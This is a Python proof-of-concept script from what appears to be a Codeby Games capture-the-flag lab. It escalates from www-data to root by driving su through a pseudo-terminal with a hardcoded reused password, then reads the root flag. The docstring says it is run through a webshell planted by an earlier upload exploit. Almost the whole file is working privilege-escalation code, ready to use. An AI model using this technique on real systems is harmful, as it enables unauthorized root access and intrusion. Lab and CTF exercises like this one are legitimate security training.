#!/usr/bin/env python3
"""
F_ArasakaProm (Codeby Games lab) — www-data -> root via credential reuse.

Run ON the target (e.g. through the webshell from poc_upload_pop_rce.py):
  python3 poc_root_su.py

su reads the password from a TTY, so a plain pipe does not work;
pty.fork() gives it one. The real root password is NOT the decoy from
/opt/arasacaprom/processing/config.php.
"""
import os
import pty
import select
import sys
import time

PW = "Settle-echo-2026!"
CMD = sys.argv[1] if len(sys.argv) > 1 else "id; cat /root/flag.txt"

pid, fd = pty.fork()
if pid == 0:
    os.execv("/usr/bin/su", ["su", "-c", CMD, "root"])

out = b""
sent = False
t0 = time.time()
while time.time() - t0 < 20:
    r, _, _ = select.select([fd], [], [], 0.5)
    if not r:
        continue
    try:
        d = os.read(fd, 65536)
    except OSError:
        break
    if not d:
        break
    out += d
    if not sent and b"assword" in out:
        os.write(fd, PW.encode() + b"\n")
        sent = True
print(out.decode("utf-8", "replace"))
